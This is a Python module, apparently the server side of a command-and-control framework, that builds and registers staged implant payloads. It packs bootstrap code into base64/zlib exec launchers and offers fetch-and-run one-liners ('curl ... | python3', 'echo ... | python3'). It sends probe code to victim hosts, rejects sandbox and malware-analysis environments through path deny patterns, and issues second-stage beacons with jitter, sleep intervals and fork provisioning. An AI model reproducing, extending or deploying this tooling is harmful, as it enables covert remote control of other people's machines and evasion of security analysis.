from __future__ import annotations

import base64
import hashlib
import hmac
import json
import re
import secrets
import time
from datetime import datetime
from pathlib import Path
from typing import Any

from .config_envelope import new_config_key, pack_config, packed_init, split_key
from .config_runtime import RUNTIME_CONFIG_SOURCE
from .crypto import open_seal, seal
from .file_store import new_id, now_iso
from .at_rest import write_encrypted_json
from .onboarding_bootstrap import BOOTSTRAP_SOURCE
from .onboarding_store import OnboardingStore
from .onboarding_transports import get_onboarding_transport_source
from .payload_builder import _DH_GENERATOR, _DH_PRIME, PayloadBuilder


class OnboardingError(Exception):
    pass


MAX_REGISTRATION_INSTANCES = 4294967295


class OnboardingManager:
    def __init__(self, runtime):
        self.runtime = runtime
        self.store = OnboardingStore(runtime.settings.data_dir)
        self.download_dir = runtime.settings.runtime_dir / "onboarding_downloads"
        self.download_dir.mkdir(parents=True, exist_ok=True)
        self._registered_tokens: set[str] | None = None

    # ---------------- rules / verifier plugins ----------------
    def _onboarding_plugins(self):
        modules = []
        for meta in self.runtime.plugins.list("server"):
            manifest = meta.get("manifest") or {}
            if not manifest.get("onboarding"):
                continue
            try:
                modules.append(self.runtime.plugins.load_module("server", meta["name"]))
            except Exception:
                continue
        return modules

    def _plugin_by_name(self, name: str):
        try:
            return self.runtime.plugins.load_module("server", name)
        except Exception:
            return None

    def _plugin_for_rule(self, rule: dict):
        return self._plugin_by_name(str(rule.get("plugin") or ""))

    def _default_rules(self):
        rules = []
        for module in self._onboarding_plugins():
            fn = getattr(module, "default_rules", None)
            if callable(fn):
                rules.extend(fn() or [])
        return rules

    def _evaluate_rules(self, rules, values, client_ip):
        checks = []
        values = values or {}
        for rule in rules or []:
            if not bool(rule.get("enabled", True)):
                continue
            module = self._plugin_for_rule(rule)
            if module is None or not callable(getattr(module, "evaluate", None)):
                checks.append({"id": rule.get("id", ""), "name": rule.get("name", ""), "plugin": rule.get("plugin", ""), "passed": False, "detail": "校验插件不可用"})
                continue
            plugin_name = str(rule.get("plugin") or "")
            value = client_ip if plugin_name == "onboard_ip" else values.get(plugin_name)
            try:
                checks.append(module.evaluate(rule, value, client_ip))
            except Exception as exc:
                checks.append({"id": rule.get("id", ""), "name": rule.get("name", ""), "plugin": plugin_name, "passed": False, "detail": str(exc)})
        return {"ok": all(item.get("passed") for item in checks), "checks": checks}

    def _probe_code_for_rules(self, rules):
        snippets = []
        probes = {}
        seen_functions = set()
        for rule in rules or []:
            if not bool(rule.get("enabled", True)):
                continue
            plugin_name = str(rule.get("plugin") or "")
            if not plugin_name or plugin_name == "onboard_ip" or plugin_name in seen_functions:
                continue
            module = self._plugin_by_name(plugin_name)
            if module is None:
                continue
            fn = getattr(module, "probe_code", None)
            code = fn() if callable(fn) else ""
            function_name = str(getattr(module, "PROBE_FUNCTION", "") or "")
            if not code or not function_name:
                continue
            seen_functions.add(plugin_name)
            snippets.append(str(code))
            probes["probe_" + secrets.token_hex(8)] = plugin_name
        if not probes:
            return {"code": "def __run_validation_probes():\n    return {}\n", "probes": {}}
        calls = []
        for temp_id, plugin_name in probes.items():
            module = self._plugin_by_name(plugin_name)
            function_name = str(getattr(module, "PROBE_FUNCTION", "") or "")
            if function_name:
                calls.append(f"    try:\n        results[{temp_id!r}] = {{\"ok\": True, \"value\": {function_name}()}}\n    except Exception as exc:\n        results[{temp_id!r}] = {{\"ok\": False, \"error\": str(exc)}}")
        wrapper = "\n\ndef __run_validation_probes():\n    results = {}\n" + "\n".join(calls) + "\n    return results\n"
        combined = "\n\n".join(snippets) + wrapper
        combined = self.runtime.pipeline.prepare(combined, "plugin", filename="<validation-probe>").source
        return {"code": combined, "probes": probes}

    @staticmethod
    def _normalize_rule(rule: dict) -> dict:
        item = dict(rule or {})
        plugin = str(item.get("plugin") or "")
        old_type = str(item.get("type") or "")
        allow_pattern = str(item.get("allow_pattern") or "")
        deny_pattern = str(item.get("deny_pattern") or "")
        if not plugin and old_type:
            if old_type.startswith("ip_"):
                plugin = "onboard_ip"
            elif old_type.startswith("path_"):
                plugin = "onboard_path"
            elif old_type.startswith("fact_"):
                fact = str(item.get("fact") or "")
                plugin = {"cpu_count": "onboard_cpu", "memory_mb": "onboard_memory", "uptime_seconds": "onboard_uptime"}.get(fact, "onboard_cpu")
            elif old_type.startswith("env_"):
                plugin = "onboard_env"
        if old_type and not allow_pattern and not deny_pattern:
            pattern = str(item.get("pattern") or "")
            if old_type.endswith("_allow"):
                allow_pattern = pattern
            elif old_type.endswith("_deny"):
                deny_pattern = pattern
        for label, pattern in (("allow_pattern", allow_pattern), ("deny_pattern", deny_pattern)):
            if len(pattern) > 2048:
                raise OnboardingError(f"{label} is too long")
            if pattern:
                try:
                    re.compile(pattern)
                except re.error as exc:
                    raise OnboardingError(f"invalid {label}: {exc}") from exc
        normalized = {
            "id": str(item.get("id") or ""),
            "name": str(item.get("name") or ""),
            "plugin": plugin,
            "allow_pattern": allow_pattern,
            "deny_pattern": deny_pattern,
            "enabled": bool(item.get("enabled", True)),
        }
        threshold_value = item.get("threshold_value", item.get("min_value", item.get("value", None)))
        if threshold_value not in (None, ""):
            operator = str(item.get("threshold_operator") or ">=")
            if operator not in {">=", "<=", ">", "<", "==", "!="}:
                raise OnboardingError("invalid threshold_operator")
            normalized["threshold_value"] = threshold_value
            normalized["threshold_operator"] = operator
        if normalized["id"] == "path_deny_common_sandbox" and "\x08" in normalized["deny_pattern"]:
            normalized["deny_pattern"] = r"(?i)/(sandbox|sample|analysis|malware|sandboxie|wine/drive_c/users/)(?:/|$)"
        return normalized

    def _rules(self) -> list[dict]:
        data = self.store.load()
        if int(data.get("rules_schema", 0)) != 4:
            data["rules"] = [self._normalize_rule(item) for item in self._default_rules()]
            data["rules_schema"] = 4
            data["rules_initialized"] = True
            self.store.save(data)
        raw_rules = [item for item in list(data.get("rules") or []) if item.get("id") != "ip_deny_empty"]
        rules = [self._normalize_rule(item) for item in raw_rules]
        if rules != raw_rules:
            data["rules"] = rules
            self.store.save(data)
        return rules

    def list_rules(self) -> list[dict]:
        return self._rules()

    def add_rule(self, rule: dict) -> dict:
        rules = self._rules()
        item = self._normalize_rule(rule)
        item["id"] = str(item.get("id") or new_id("rule_"))
        if any(existing.get("id") == item["id"] for existing in rules):
            raise OnboardingError("rule id already exists")
        rules.append(item)
        self.store.update(lambda data: data.update({"rules": rules, "rules_initialized": True}))
        return item

    def update_rule(self, rule_id: str, rule: dict) -> dict:
        rules = self._rules()
        for index, item in enumerate(rules):
            if item.get("id") == rule_id:
                merged = self._normalize_rule({**item, **rule, "id": rule_id})
                rules[index] = merged
                self.store.update(lambda data: data.update({"rules": rules, "rules_initialized": True}))
                return merged
        raise OnboardingError("rule not found")

    def delete_rule(self, rule_id: str) -> dict:
        rules = self._rules()
        remaining = [item for item in rules if item.get("id") != rule_id]
        if len(remaining) == len(rules):
            raise OnboardingError("rule not found")
        self.store.update(lambda data: data.update({"rules": remaining, "rules_initialized": True}))
        return {"deleted": rule_id, "count": len(remaining)}

    def list_registrations(self, include_secrets: bool = True) -> list[dict]:
        data = self.store.load()
        hidden = {"deployment_token_hash", "one_time_token_hash", "dh_private"}
        if not include_secrets:
            hidden |= {"registration_id", "instance_token", "client_pub", "probes", "beacon_id", "client_ip"}
        items = []
        for key in ("registrations", "one_time"):
            for item in (data.get(key) or {}).values():
                if isinstance(item, dict):
                    items.append({k: v for k, v in item.items() if k not in hidden})
        items.sort(key=lambda item: item.get("created_at", ""), reverse=True)
        return items

    # ---------------- bootstrap download records ----------------
    def _write_download(self, token: str, source: str, kind: str, methods: dict | None = None, expires_at: float = 0) -> None:
        record = {
            "id": new_id("pl_") if False else token,
            "token": token,
            "name": "注册载荷" if kind == "registration" else "一次性载荷",
            "payload_type": kind,
            "expires_at": expires_at,
            "revoked": False,
            "_normal_launcher": source,
            "download_url": f"{self.runtime.data_plane.base_url}/p/{token}",
            "methods": methods or {},
        }
        try:
            self.download_dir.chmod(0o700)
        except OSError:
            pass
        path = self.download_dir / f"{token}.json"
        write_encrypted_json(path, self.runtime.settings.data_dir, {"record": record, "source": source})

    def _bootstrap_source(self, config: dict) -> str:
        root = Path(__file__).resolve().parent
        crypto_source = (root / "crypto.py").read_text(encoding="utf-8")
        config_key = new_config_key()
        config_blob = pack_config(config, config_key, b"cfg-onboard")
        config_init = packed_init(config_blob, split_key(config_key), b"cfg-onboard")
        body = BOOTSTRAP_SOURCE.replace("CONFIG = __ONBOARD_CONFIG__", config_init)
        body = body.replace("# __ONBOARD_TRANSPORT_CODE__", get_onboarding_transport_source(str(config.get("protocol", "tcp"))))
        source = crypto_source + "\n\n" + RUNTIME_CONFIG_SOURCE + "\n\n" + body
        return self.runtime.pipeline.prepare(source, "payload", filename="<registration-bootstrap>").source

    @staticmethod
    def _launcher(source: str) -> str:
        import base64
        import zlib
        return 'import base64,zlib;exec(zlib.decompress(base64.b64decode("' + base64.b64encode(zlib.compress(source.encode("utf-8"), 9)).decode() + '")))'

    def _listener(self, listener_id: str) -> dict:
        listener = self.runtime.listeners.get(listener_id)
        if listener.get("status") not in {"listening", "starting"}:
            raise OnboardingError("onboarding listener is not listening")
        return listener

    def _create_download(self, *, kind: str, stage2_listener_id: str, name: str,
                         max_instances: int, settings: dict, mode: str = "registration",
                         ttl_seconds: int = 0, public_host: str = "") -> dict:
        self.runtime.data_plane.ensure_ready()
        stage2 = self._listener(stage2_listener_id)
        override_host = str(public_host or "").strip()
        if override_host and not re.fullmatch(r"[A-Za-z0-9._:\[\]-]{1,253}", override_host):
            raise OnboardingError("public_host must be an IP address or domain name")
        deployment_id = new_id("dep_")
        deployment_token = secrets.token_urlsafe(32)
        dh_private = secrets.randbelow(_DH_PRIME - 3) + 2
        dh_server_pub = pow(_DH_GENERATOR, dh_private, _DH_PRIME)
        one_time_id = new_id("fork_") if kind == "fork" else new_id("onetime_") if kind == "one_time" else ""
        one_time_token = secrets.token_urlsafe(32) if kind in {"one_time", "fork"} else ""
        try:
            ttl_value = int(ttl_seconds or 0)
        except (TypeError, ValueError):
            ttl_value = 0
        expires_at = 0 if ttl_value <= 0 else time.time() + max(30, ttl_value)
        mode = "fork" if kind == "fork" else "one_time" if kind == "one_time" else "registration"
        record = {
            "id": deployment_id,
            "deployment_id": deployment_id,
            "key_id": one_time_id if mode in {"one_time", "fork"} else deployment_id,
            "one_time_id": one_time_id,
            "mode": mode,
            "name": name,
            "created_at": now_iso(),
            "deployment_token_hash": hashlib.sha256(deployment_token.encode()).hexdigest(),
            "one_time_token_hash": hashlib.sha256(one_time_token.encode()).hexdigest() if one_time_token else "",
            "used_instances": 0,
            "max_instances": max(1, min(MAX_REGISTRATION_INSTANCES, int(max_instances if max_instances is not None else 3))),
            "expires_at": expires_at,
            "revoked": False,
            "stage2_listener_id": stage2_listener_id,
            "stage2_protocol": stage2.get("protocol"),
            "stage2_host": override_host or stage2.get("public_host") or stage2.get("host") or "127.0.0.1",
            "connect_host": override_host,
            "stage2_port": int(stage2["port"]),
            "dh_prime": str(_DH_PRIME),
            "dh_generator": _DH_GENERATOR,
            "dh_private": str(dh_private),
            "dh_server_pub": str(dh_server_pub),
            "settings": settings,
        }
        stage2_options = stage2.get("options") or {}
        config = {
            "mode": mode,
            "key_id": one_time_id if mode in {"one_time", "fork"} else deployment_id,
            "beacon_id": one_time_id,
            "protocol": stage2.get("protocol"),
            "host": override_host or stage2.get("public_host") or stage2.get("host") or "127.0.0.1",
            "port": int(stage2["port"]),
            "dh_prime": str(_DH_PRIME),
            "dh_generator": _DH_GENERATOR,
            "dh_server_pub": str(dh_server_pub),
            "dns_domain": str((override_host if override_host and str(stage2.get("protocol")).lower() == "dns" and not re.fullmatch(r"[0-9.]+", override_host) else "") or stage2_options.get("dns_domain") or stage2.get("dns_domain") or ""),
            "dns_resolver": str(stage2_options.get("dns_resolver") or ""),
            "dns_resolver_port": int(stage2_options.get("dns_resolver_port") or 53),
        }
        if mode in {"one_time", "fork"}:
            config["one_time_id"] = one_time_id
            config["one_time_token"] = one_time_token
        else:
            config["deployment_id"] = deployment_id
            config["deployment_token"] = deployment_token
        if str(stage2.get("protocol")).lower() == "https":
            cert_path = self.runtime.settings.config_dir / "server.crt"
            if cert_path.exists():
                config["tls_ca_pem"] = cert_path.read_text(encoding="utf-8")
        source = self._bootstrap_source(config)
        launcher = self._launcher(source)
        download_token = secrets.token_urlsafe(24)
        record["download_token"] = download_token
        record["download_url"] = f"{self.runtime.data_plane.base_url}/p/{download_token}"
        builder = PayloadBuilder(self.runtime)
        methods = {
            "direct_echo": "echo '" + launcher + "' | python3",
            "short_downloader": builder._short_loader(record["download_url"], obfuscated=False),
            "curl": f'curl -fsSL "{record["download_url"]}" | python3',
        }
        obfuscated_methods = {"direct_echo": False, "short_downloader": False, "curl": False}
        # Keep the bootstrap as a transient active payload so the existing
        # payload.obfuscate action can regenerate any of the three methods.
        transient = {
            "id": deployment_id,
            "token": download_token,
            "name": name,
            "payload_type": kind,
            "listener_id": stage2_listener_id,
            "protocol": stage2.get("protocol"),
            "host": record["stage2_host"],
            "port": record["stage2_port"],
            "download_url": record["download_url"],
            "size": len(launcher.encode("utf-8")),
            "settings": settings,
            "methods": dict(methods),
            "obfuscated_methods": dict(obfuscated_methods),
            "obfuscated": False,
            "_source": source,
            "_normal_launcher": launcher,
            "_obfuscated_launcher": "",
            "_direct_echo_launcher": "",
        }
        self.runtime.active_payloads[download_token] = transient
        self._write_download(download_token, launcher, kind, methods=methods, expires_at=expires_at)
        self.store.update(lambda data: data.setdefault("deployments", {}).__setitem__(deployment_id, record))
        return {
            "ok": True,
            "payload_type": kind,
            "id": deployment_id,
            "name": name,
            "deployment_id": deployment_id,
            "beacon_id": one_time_id if kind == "one_time" else "",
            "protocol": stage2.get("protocol"),
            "host": record["stage2_host"],
            "port": record["stage2_port"],
            "size": len(launcher.encode("utf-8")),
            "download_url": record["download_url"],
            "methods": methods,
            "settings": settings,
            "obfuscated_methods": obfuscated_methods,
        }

    def generate_registration_payload(self, args: dict) -> dict:
        settings = {
            "fast_interval": float(args.get("fast_interval", 5)),
            "slow_interval": float(args.get("slow_interval", 30)),
            "finish_delay": float(args.get("finish_delay", 5)),
            "jitter": float(args.get("jitter", 0.2)),
            "max_concurrent_tasks": int(args.get("max_concurrent_tasks", 8)),
            "fallback_after_seconds": float(args.get("fallback_after_seconds", 300)),
        }
        try:
            max_instances = int(args.get("max_instances", 3))
        except (TypeError, ValueError) as exc:
            raise OnboardingError("max_instances must be a positive integer") from exc
        if max_instances < 1 or max_instances > MAX_REGISTRATION_INSTANCES:
            raise OnboardingError(f"max_instances must be between 1 and {MAX_REGISTRATION_INSTANCES}")
        return self._create_download(
            kind="registration",
            stage2_listener_id=str(args.get("listener_id", "")),
            name=str(args.get("name", "注册载荷")),
            max_instances=max_instances,
            settings=settings,
            ttl_seconds=int(args.get("ttl_seconds", 0) or 0),
            public_host=str(args.get("public_host") or args.get("host") or ""),
        )

    def generate_one_time_payload(self, args: dict) -> dict:
        settings = {
            "fast_interval": float(args.get("fast_interval", 5)),
            "slow_interval": float(args.get("slow_interval", 30)),
            "finish_delay": float(args.get("finish_delay", 5)),
            "jitter": float(args.get("jitter", 0.2)),
            "max_concurrent_tasks": int(args.get("max_concurrent_tasks", 8)),
            "fallback_after_seconds": float(args.get("fallback_after_seconds", 300)),
        }
        return self._create_download(
            kind="one_time",
            stage2_listener_id=str(args.get("listener_id", "")),
            name=str(args.get("name", "一次性载荷")),
            max_instances=1,
            settings=settings,
            ttl_seconds=int(args.get("ttl_seconds", 0) or 0),
            public_host=str(args.get("public_host") or args.get("host") or ""),
        )

    # ---------------- crypto / registration ----------------
    def _deployment_by_id(self, deployment_id: str) -> dict | None:
        return self.store.load().get("deployments", {}).get(deployment_id)

    def _deployment_by_one_time_id(self, one_time_id: str) -> dict | None:
        for record in (self.store.load().get("deployments") or {}).values():
            if isinstance(record, dict) and str(record.get("one_time_id", "")) == str(one_time_id):
                return record
        return None

    def _key(self, deployment: dict, client_pub: str) -> bytes:
        try:
            client_value = int(client_pub)
            prime = int(deployment["dh_prime"])
            if not 1 < client_value < prime - 1:
                raise ValueError("client public key out of range")
            shared = pow(client_value, int(deployment["dh_private"]), prime)
        except Exception as exc:
            raise OnboardingError(f"invalid client public key: {exc}")
        return hashlib.sha256(
            str(shared).encode("ascii") + b"reg-kx-v1" + str(deployment.get("key_id") or deployment["deployment_id"]).encode("utf-8")
        ).digest()

    def _seal_response(self, key: bytes, value: dict) -> dict:
        sealed = seal(key, json.dumps(value, ensure_ascii=False).encode("utf-8"), b"reg-out")
        return {"data": base64.b64encode(sealed).decode("ascii")}

    def _decrypt(self, key: bytes, encoded: str) -> dict:
        return json.loads(open_seal(key, base64.b64decode(encoded), b"reg-in").decode("utf-8"))

    def _issue_stage2(self, registration: dict, deployment: dict, client_ip: str) -> dict:
        builder = PayloadBuilder(self.runtime)
        settings = deployment.get("settings") or {}
        payload = builder.generate(
            listener_id=deployment["stage2_listener_id"],
            name=f"注册实例 {registration.get('registration_id', '')}",
            fast_interval=float(settings.get("fast_interval", 5)),
            slow_interval=float(settings.get("slow_interval", 30)),
            finish_delay=float(settings.get("finish_delay", 5)),
            jitter=float(settings.get("jitter", 0.2)),
            max_concurrent_tasks=int(settings.get("max_concurrent_tasks", 8)),
            fallback_after_seconds=float(settings.get("fallback_after_seconds", 300)),
            beacon_id=str(registration.get("beacon_id", "")),
            token=str(registration.get("instance_token", "")),
            public_host_override=str(deployment.get("connect_host") or ""),
        )
        record = self.runtime.active_payloads.get(payload["token"], {})
        record["_onboarding_instance"] = True
        self.runtime.active_payloads[payload["token"]] = record
        self.runtime._persist_active_payload(payload["token"], record, self.runtime.payload_sources.get(payload["id"], ""))
        stage2 = record.get("_source") or ""
        if not stage2:
            return {"phase": "rejected", "checks": [{"name": "stage2 generation", "passed": False, "detail": "source unavailable"}]}
        return {
            "phase": "online",
            "beacon_id": payload["beacon_id"],
            "token": payload["token"],
            "stage2": stage2,
        }

    def register(self, query: dict, client_ip: str = "") -> dict:
        deployment_id = str(query.get("deployment_id", ""))
        one_time_id = str(query.get("one_time_id", ""))
        client_pub = str(query.get("client_pub", ""))
        encoded = str(query.get("data", ""))
        deployment = self._deployment_by_one_time_id(one_time_id) if one_time_id else self._deployment_by_id(deployment_id)
        if not deployment or deployment.get("revoked"):
            return {"data": ""}
        expires_at = float(deployment.get("expires_at") or 0)
        if expires_at and expires_at <= time.time():
            return {"data": ""}
        deployment_id = str(deployment.get("deployment_id", ""))
        try:
            key = self._key(deployment, client_pub)
        except OnboardingError:
            return {"data": ""}
        try:
            inner = self._decrypt(key, encoded)
        except Exception:
            return {"data": ""}
        if one_time_id:
            if str(inner.get("one_time_id", "")) != one_time_id:
                return self._seal_response(key, {"phase": "rejected", "checks": [{"name": "one-time identity", "passed": False}]})
        elif str(inner.get("deployment_id", "")) != deployment_id:
            return self._seal_response(key, {"phase": "rejected", "checks": [{"name": "deployment", "passed": False}]})
        try:
            sent_at = float(inner.get("sent_at", 0) or 0)
        except (TypeError, ValueError):
            sent_at = 0
        nonce = str(inner.get("nonce", ""))
        if not nonce or len(nonce) < 16 or abs(time.time() - sent_at) > 300:
            return self._seal_response(key, {"phase": "rejected", "checks": [{"name": "nonce/timestamp", "passed": False}]})
        if deployment.get("mode") == "registration":
            inner_token = str(inner.get("deployment_token", ""))
            expected = str(deployment.get("deployment_token_hash", ""))
            if not expected or not hmac.compare_digest(expected, hashlib.sha256(inner_token.encode()).hexdigest()):
                return self._seal_response(key, {"phase": "rejected", "checks": [{"name": "deployment token", "passed": False}]})
        else:
            one_time_token = str(inner.get("one_time_token", ""))
            expected_one = str(deployment.get("one_time_token_hash", ""))
            if not expected_one or not hmac.compare_digest(expected_one, hashlib.sha256(one_time_token.encode()).hexdigest()):
                return self._seal_response(key, {"phase": "rejected", "checks": [{"name": "one-time token", "passed": False}]})
        rules = self._rules()
        probe_rules = [rule for rule in rules if rule.get("plugin") != "onboard_ip" and rule.get("enabled", True)]
        probe = self._probe_code_for_rules(probe_rules)
        registration_id = new_id("reg_")
        registration = {
            "registration_id": registration_id,
            "deployment_id": deployment_id,
            "beacon_id": "",
            "instance_token": "",
            "client_pub": client_pub,
            "client_ip": client_ip,
            "mode": deployment.get("mode", "registration"),
            "created_at": now_iso(),
            "status": "pending_verify",
            "probes": probe["probes"],
            "online_attempted": False,
        }
        def reserve_registration(stored):
            dep = stored.setdefault("deployments", {}).get(deployment_id)
            if not dep or dep.get("revoked"):
                return False
            nonces = dict(dep.get("onboarding_nonces") or {})
            now_ts = time.time()
            nonces = {key: value for key, value in nonces.items() if isinstance(value, (int, float)) and now_ts - value <= 600}
            if nonce in nonces:
                return False
            max_instances = max(1, min(MAX_REGISTRATION_INSTANCES, int(dep.get("max_instances", 1))))
            if dep.get("mode") in {"one_time", "fork"}:
                if dep.get("one_time_consumed_at"):
                    return False
            active = [
                item for item in (stored.get("registrations") or {}).values()
                if item.get("deployment_id") == deployment_id and item.get("status") in {"pending_verify", "verified", "online"}
            ]
            if len(active) >= max_instances:
                return False
            nonces[nonce] = now_ts
            dep["onboarding_nonces"] = nonces
            if dep.get("mode") in {"one_time", "fork"}:
                dep["one_time_consumed_at"] = now_iso()
                dep["one_time_consumed_nonce"] = nonce
            stored.setdefault("registrations", {})[registration_id] = registration
            return True
        if not self.store.update(reserve_registration):
            return self._seal_response(key, {"phase": "rejected", "checks": [{"name": "instance limit", "passed": False}]})
        return self._seal_response(key, {
            "phase": "verify",
            "registration_id": registration_id,
            "code": probe["code"],
            "checks": [],
        })

    def verify(self, body: dict, client_ip: str = "") -> dict:
        registration_id = str(body.get("registration_id", ""))
        client_pub = str(body.get("client_pub", ""))
        data = self.store.load()
        registration = (data.get("registrations") or {}).get(registration_id)
        if not registration or registration.get("status") != "pending_verify":
            return {"data": ""}
        if not hmac.compare_digest(str(client_pub), str(registration.get("client_pub", ""))):
            return {"data": ""}
        deployment = self._deployment_by_id(str(registration.get("deployment_id", "")))
        if not deployment or deployment.get("revoked") or (float(deployment.get("expires_at") or 0) and float(deployment["expires_at"]) <= time.time()):
            return {"data": ""}
        try:
            key = self._key(deployment, client_pub)
        except OnboardingError:
            return {"data": ""}
        try:
            inner = self._decrypt(key, str(body.get("data", "")))
        except Exception:
            return {"data": ""}
        probe_results = inner.get("probe_results") or {}
        values = {}
        bad = []
        for temp_id, plugin_name in (registration.get("probes") or {}).items():
            item = probe_results.get(temp_id)
            if not isinstance(item, dict) or not item.get("ok"):
                bad.append({"id": temp_id, "name": plugin_name, "plugin": plugin_name, "passed": False, "detail": (item or {}).get("error", "probe result missing")})
                continue
            values[plugin_name] = item.get("value")
        if bad:
            self.store.update(lambda stored: stored.setdefault("registrations", {}).get(registration_id, {}).update({"status": "verify_rejected"}))
            return self._seal_response(key, {"phase": "rejected", "registration_id": registration_id, "checks": bad})
        result = self._evaluate_rules(self._rules(), values, client_ip)
        if not result.get("ok"):
            self.store.update(lambda stored: stored.setdefault("registrations", {}).get(registration_id, {}).update({"status": "verify_rejected"}))
            return self._seal_response(key, {"phase": "rejected", "registration_id": registration_id, "checks": result.get("checks", [])})
        beacon_id = new_id("beacon_")
        instance_token = secrets.token_urlsafe(24)
        def mark_verified(stored):
            item = stored.setdefault("registrations", {}).get(registration_id)
            if item:
                item.update({
                    "status": "verified",
                    "beacon_id": beacon_id,
                    "instance_token": instance_token,
                    "verified_at": now_iso(),
                    "online_attempted": False,
                })
        self.store.update(mark_verified)
        return self._seal_response(key, {
            "phase": "registered",
            "registration_id": registration_id,
            "beacon_id": beacon_id,
            "instance_token": instance_token,
            "checks": result.get("checks", []),
        })

    def online(self, body: dict, client_ip: str = "") -> dict:
        registration_id = str(body.get("registration_id", ""))
        client_pub = str(body.get("client_pub", ""))
        data = self.store.load()
        registration = (data.get("registrations") or {}).get(registration_id)
        if not registration or registration.get("status") != "verified" or registration.get("online_attempted"):
            return {"data": ""}
        if not hmac.compare_digest(str(client_pub), str(registration.get("client_pub", ""))):
            return {"data": ""}
        deployment = self._deployment_by_id(str(registration.get("deployment_id", "")))
        if not deployment or deployment.get("revoked") or (float(deployment.get("expires_at") or 0) and float(deployment["expires_at"]) <= time.time()):
            return {"data": ""}
        try:
            key = self._key(deployment, client_pub)
        except OnboardingError:
            return {"data": ""}
        try:
            inner = self._decrypt(key, str(body.get("data", "")))
        except Exception:
            return {"data": ""}
        if str(inner.get("beacon_id", "")) != str(registration.get("beacon_id", "")) or str(inner.get("instance_token", "")) != str(registration.get("instance_token", "")):
            return self._seal_response(key, {"phase": "rejected", "registration_id": registration_id, "checks": [{"name": "identity", "passed": False}]})
        result = self._issue_stage2(registration, deployment, client_ip)
        if result.get("phase") == "online":
            def mark_online_success(stored):
                item = stored.setdefault("registrations", {}).get(registration_id)
                if item:
                    item["online_attempted"] = True
                    item["online_attempted_at"] = now_iso()
            self.store.update(mark_online_success)
            self._complete_registration(registration_id, result)
        return self._seal_response(key, result)

    def _complete_registration(self, registration_id: str, result: dict) -> None:
        def update(data):
            registration = data.get("registrations", {}).get(registration_id)
            if not registration:
                return
            registration.update({
                "status": "online",
                "online_at": now_iso(),
                "beacon_id": result.get("beacon_id", ""),
                "instance_token": result.get("token", ""),
            })
            deployment = data.get("deployments", {}).get(registration.get("deployment_id"))
            if deployment:
                deployment["used_instances"] = int(deployment.get("used_instances", 0)) + 1
                if deployment.get("mode") in {"one_time", "fork"}:
                    deployment["revoked"] = True
                    deployment["used_at"] = now_iso()
        self.store.update(update)
        if self._registered_tokens is not None:
            self._registered_tokens.add(str(result.get("token") or ""))

    def cleanup_stale(self, max_age_seconds: int = 86400) -> int:
        cutoff = time.time() - max(60, int(max_age_seconds))
        removed = 0
        def cleanup(data):
            nonlocal removed
            keep = {}
            for registration_id, item in (data.get("registrations") or {}).items():
                if item.get("status") not in {"pending_verify", "verify_rejected"}:
                    keep[registration_id] = item
                    continue
                try:
                    created = datetime.fromisoformat(str(item.get("created_at", ""))).timestamp()
                except Exception:
                    created = time.time()
                if created < cutoff:
                    removed += 1
                else:
                    keep[registration_id] = item
            data["registrations"] = keep
        self.store.update(cleanup)
        self._registered_tokens = None
        return removed

    def provision_fork(self, parent_payload: dict) -> dict:
        """Create a one-time bootstrap that re-runs the full registration flow."""
        stage2_listener_id = str(parent_payload.get("listener_id") or "")
        if not stage2_listener_id:
            raise OnboardingError("fork parent has no stage2 listener")
        settings = parent_payload.get("settings") or {}
        result = self._create_download(
            kind="fork",
            stage2_listener_id=stage2_listener_id,
            name="Fork 注册载荷",
            max_instances=1,
            settings={
                "fast_interval": float(settings.get("fast_interval", 5)),
                "slow_interval": float(settings.get("slow_interval", 30)),
                "finish_delay": float(settings.get("finish_delay", 5)),
                "jitter": float(settings.get("jitter", 0.2)),
                "max_concurrent_tasks": int(settings.get("max_concurrent_tasks", 8)),
                "fallback_after_seconds": float(settings.get("fallback_after_seconds", 300)),
            },
        )
        result["fork_parent_beacon_id"] = parent_payload.get("beacon_id", "")
        return result


    def _registered_token_set(self) -> set[str]:
        if self._registered_tokens is None:
            data = self.store.load()
            self._registered_tokens = {
                str(item.get("instance_token"))
                for item in (data.get("registrations") or {}).values()
                if item.get("status") == "online" and item.get("instance_token")
            }
        return self._registered_tokens

    def is_registered_token(self, token: str) -> bool:
        token = str(token)
        if token in self._registered_token_set():
            return True
        # Do not cache misses: registrations can be completed by another path.
        data = self.store.load()
        for item in (data.get("registrations") or {}).values():
            if item.get("instance_token") == token and item.get("status") == "online":
                self._registered_tokens.add(token)
                return True
        return False
